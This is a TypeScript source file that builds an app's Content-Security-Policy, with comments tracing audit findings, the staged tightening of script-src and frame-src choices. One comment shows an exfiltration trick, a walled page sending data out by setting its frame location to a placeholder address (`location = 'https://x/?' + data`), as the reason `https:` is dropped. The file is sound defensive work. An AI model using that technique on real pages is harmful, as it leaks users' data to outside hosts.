// The Content-Security-Policy of the app's main page (renderer/index.html), built in ONE place. Vite stamps it into
// index.html as a <meta> tag (vite.config.ts), covering the desktop window, the phone's browser and the Android WebView.
//
// STATUS (task 21, 2026-12-11): script-src stays wide. The desktop window and a phone's browser now frame pages and HTML previews from
// the walled-off address, which does not inherit this policy, but the Android app's wall is built and not yet proven on a device, and
// the UI workbench (pictures, journeys) still frames in-page. Each such frame INHERITS script-src, so enforcing `'self'` would break HTML previews
// and pages there, and the page's own inline boot script (index.html) would be refused too. The `candidate` option below is the policy
// to enforce once those are gone; its violations are listed in the design note ("Changed while building").
//
// WHY it exists (2026-10-30 security audit F4): the app's own comments said "the app's CSP blocks file://" but there was none,
// so a stray script or a theme stylesheet could contact any website. Vite stamps this policy into index.html as a <meta> tag
// (vite.config.ts), which covers all three ways the page is served: the desktop window (file://), the phone's browser and
// the Android WebView.
//
// HONEST LIMIT: this does NOT stop data being sent out (images, websockets, frames and https scripts are still allowed).
// It guards against stray fetch calls and plugins, nothing more.

import { ANDROID_WALL_PROVEN } from './android-wall';

/** Hosts the page itself calls with fetch(): the marketplace/account Worker. Game lobbies use a wss: socket (allowed below). */
const API_HOSTS = ['https://api.youcoded.ai'];

export function buildAppCsp(opts: { workbench?: boolean; wallOrigin?: string; officeOrigins?: string[]; candidate?: boolean; androidWall?: boolean; phoneApp?: boolean } = {}): string {
  // WHY `candidate` (pages sharing task 21, design 4.5 "order for the CSP tightening"): the policy the app WOULD ship once nothing
  // inherits its script-src any more: scripts only from the app's own files. It is never what a person's app enforces today. It is
  // sent beside the real policy as `Content-Security-Policy-Report-Only` by the phone-browser server, and built into a throwaway
  // photo-only copy (YC_CSP_CANDIDATE=1, vite.config.ts) so `shoot --check` and the journeys list every screen that would break.
  // See the Status block at the top of this file for why it is NOT enforced yet.
  const scriptSrc = opts.candidate ? "script-src 'self'" : "script-src 'self' 'unsafe-inline' 'unsafe-eval' blob: https:";
  // WHY (pages sharing task 20): the second-port wall address a phone's browser frames. Sent by remote-server.ts as an HTTP header with
  // the one exact origin (host and port) it reached the app at. The Android app's page is a bundled copy whose <meta> cannot know
  // a port, so the build made for it (`androidWall`) names the phone's own loopback, any port, instead.
  // WHY that only while ANDROID_WALL_PROVEN (review 3, finding 8): with the Android wall switched off nothing listens there, and every
  // other build (the desktop window, the phone's browser with its wall down) gained a loopback frame source nothing uses.
  const wall = opts.wallOrigin ? ` ${opts.wallOrigin}` : (opts.androidWall && ANDROID_WALL_PROVEN ? ' http://127.0.0.1:*' : '');
  // The UI workbench (a browser page with a fake backend, never shipped) frames the Office editor from, and fetches its sample
  // documents from, a local practice server on a changing port. Nothing in the real app does this (it uses the office: scheme).
  const workbenchHosts = opts.workbench ? ' http://127.0.0.1:* http://localhost:*' : '';
  // WHY no `https:` once a wall origin is named (review 3, finding 3): a walled page can move its OWN frame, and a browser checks that move
  // against this list. With `https:` here a hostile page could send what it read to any web address (`location = 'https://x/?' + data`);
  // proven in a real browser by scripts/wall-remote-check.cjs. A phone browser with the wall up frames nothing from the web in the app's own
  // page (previews and pages are walled documents, whose nested frames follow THEIR policy), so nothing a person sees is lost.
  // Without a wall origin (workbench, the Android bundled page, a phone with no wall) in-page frames still need `https:` for previews' embeds.
  const webFrames = opts.wallOrigin ? '' : ' https:';
  // A paired computer serves its Office editor to a phone over plain http (office-phone-door.ts). Its own page names the exact
  // addresses; the phone apps' bundled page cannot know the computer's, and the apps themselves let http reach only Tailscale.
  const office = opts.officeOrigins ? ` ${opts.officeOrigins.join(' ')}` : (opts.phoneApp ? ' http:' : '');
  return [
    "default-src 'self'",
    // See the long note above: inline + eval + https because srcdoc frames inherit this list.
    scriptSrc,
    "style-src 'self' 'unsafe-inline' https:",
    "img-src 'self' data: blob: file: theme-asset: https: http:",
    "font-src 'self' data: file: theme-asset: https:",
    "media-src 'self' data: blob: file: theme-asset: https:",
    // ws:/wss: because the phone app and a second computer connect to the host by any address.
    `connect-src 'self' file: data: blob: theme-asset: ws: wss: ${API_HOSTS.join(' ')}${workbenchHosts}`,
    // about:srcdoc frames (previews, pages) are always allowed; office: is the document editor; https: for embeds in previews.
    // ycwall: is the walled-off address pages and HTML previews load from (task 18), like office: for the editor.
    `frame-src 'self' office: ycwall: blob:${webFrames}${wall}${office}${workbenchHosts}`,
    "worker-src 'self' blob:",
    "object-src 'none'",
    // No <form> may post anywhere (inherited by previews, which also set their own).
    "form-action 'none'",
  ].join('; ');
}
